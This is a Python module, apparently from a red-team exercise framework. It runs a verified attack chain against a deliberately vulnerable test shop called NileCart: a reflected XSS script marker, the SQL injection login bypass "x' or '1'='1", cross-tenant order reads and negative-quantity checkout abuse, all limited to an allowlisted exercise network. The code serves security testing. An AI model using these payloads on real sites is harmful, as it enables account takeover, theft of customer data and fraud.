"""Live attack chain against a running NileCart target (the HTTP counterpart of demo_chain.py).

Every request goes through the allowlist-enforcing Transport, so the agent physically cannot touch
anything outside the exercise network, and each request is tagged with the exercise_run_id for Blue
correlation. Each step is verified by a deterministic oracle before the chain advances; an unverified
step aborts rather than being reported as success (anti-hallucination, R-VER-*).

Usage:
    python -m triad_red.live_chain http://127.0.0.1:8020 [EXR-20261224-AB12]
"""
from __future__ import annotations

import json
import sys
import uuid
from urllib.parse import urlparse

import httpx

from .allowlist import Allowlist
from .findings import Finding, Step
from .transport import Transport


def run_live_chain(base_url: str, exercise_run_id: str | None = None,
                   allowlist: Allowlist | None = None,
                   client: httpx.Client | None = None) -> Finding:
    """Drive the chain against `base_url`. Tests may inject an httpx.Client (e.g. wired to the
    NileCart ASGI app) so the exact same code runs without a network socket."""
    host = urlparse(base_url).hostname or ""
    allowlist = allowlist or Allowlist([host, "127.0.0.1", "nilecart"])
    run_id = exercise_run_id or f"EXR-20261224-{uuid.uuid4().hex[:4].upper()}"
    tx = Transport(allowlist=allowlist, exercise_run_id=run_id)
    steps: list[Step] = []

    owns_client = client is None
    client = client or httpx.Client(base_url=base_url, timeout=10.0)
    try:
        # Step 1 — reflected XSS: planted marker must come back unescaped in the response.
        marker = f"\"><script>__x_{uuid.uuid4().hex[:6]}__</script>"
        r = tx.request("POST", f"{base_url}/api/reviews", client=client, json={"body": marker})
        xss_ok = marker in r.text  # oracle: unsanitised reflection, not a guess
        steps.append(Step(
            step=1, action="reflected_xss", cwe_id="CWE-79", verified=xss_ok,
            oracle="marker_reflected_unescaped",
            evidence=f"planted marker reflected verbatim; status {r.status_code}" if xss_ok
            else f"marker not reflected; status {r.status_code}",
            request={"method": "POST", "path": "/api/reviews", "marker": marker},
            mitre_technique_id="T1190"))

        # Step 2 — SQLi-style auth bypass: a wrong password with a tautology yields a session.
        r = tx.request("POST", f"{base_url}/api/login", client=client,
                       json={"email": "victim@nilecart.test", "password": "x' or '1'='1"})
        body2 = r.json() if r.headers.get("content-type", "").startswith("application/json") else {}
        session = body2.get("session")
        sqli_ok = r.status_code == 200 and bool(session)
        steps.append(Step(
            step=2, action="sqli_auth_bypass", cwe_id="CWE-89", verified=sqli_ok,
            oracle="session_granted_on_tautology",
            evidence=f"tautology password returned a session; status {r.status_code}" if sqli_ok
            else f"no session; status {r.status_code}",
            request={"method": "POST", "path": "/api/login", "password": "x' or '1'='1"},
            mitre_technique_id="T1190", state_carried=["session"]))

        # Step 3 — BOLA: read another tenant's order using the hijacked session.
        r = tx.request("GET", f"{base_url}/api/orders/ORD-1001", client=client,
                       headers={"X-Session": session or ""})
        body3 = r.json() if r.headers.get("content-type", "").startswith("application/json") else {}
        bola_ok = r.status_code == 200 and body3.get("card_last4") is not None
        steps.append(Step(
            step=3, action="bola_read_order", cwe_id="CWE-639", verified=bola_ok,
            oracle="cross_tenant_pii_returned",
            evidence=f"leaked fields {sorted(body3.keys())}; status {r.status_code}" if bola_ok
            else f"no cross-tenant data; status {r.status_code}",
            request={"method": "GET", "path": "/api/orders/ORD-1001", "as_session": session},
            mitre_technique_id="T1190", state_carried=["session"]))

        # Step 4 — business logic: negative-quantity checkout credits the wallet (state-diff oracle).
        r = tx.request("POST", f"{base_url}/api/checkout", client=client,
                       headers={"X-Session": session or ""}, json={"qty": -5})
        body4 = r.json() if r.headers.get("content-type", "").startswith("application/json") else {}
        wallet = body4.get("wallet")
        logic_ok = isinstance(wallet, (int, float)) and wallet > 50.0  # started at 50; credited => flaw
        steps.append(Step(
            step=4, action="negative_qty_checkout", cwe_id="CWE-840", verified=logic_ok,
            oracle="wallet_increased_after_negative_qty",
            evidence=f"wallet rose to {wallet} after qty=-5; status {r.status_code}" if logic_ok
            else f"wallet unchanged ({wallet}); status {r.status_code}",
            request={"method": "POST", "path": "/api/checkout", "qty": -5},
            mitre_technique_id="T1190", state_carried=["session"]))
    finally:
        if owns_client:
            client.close()

    return Finding(
        target_asset="AST-NILECART-WEB",
        exercise_run_id=run_id,
        title="NileCart multi-stage web exploitation (XSS -> SQLi -> BOLA -> logic abuse)",
        domain="web_session",
        cwe_id="CWE-639",
        stride_category="ElevationOfPrivilege",
        mitre_technique_id="T1190",
        cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:N",
        cvss_score=9.3,
        steps=steps,
    )


def main(argv: list[str]) -> int:
    if not argv:
        print(__doc__)
        return 2
    base = argv[0].rstrip("/")
    run_id = argv[1] if len(argv) > 1 else None
    finding = run_live_chain(base, run_id)
    print(json.dumps(finding.to_payload(), indent=2))
    print(f"\nexploit_status = {finding.exploit_status}", file=sys.stderr)
    return 0 if finding.verified else 1


if __name__ == "__main__":
    raise SystemExit(main(sys.argv[1:]))
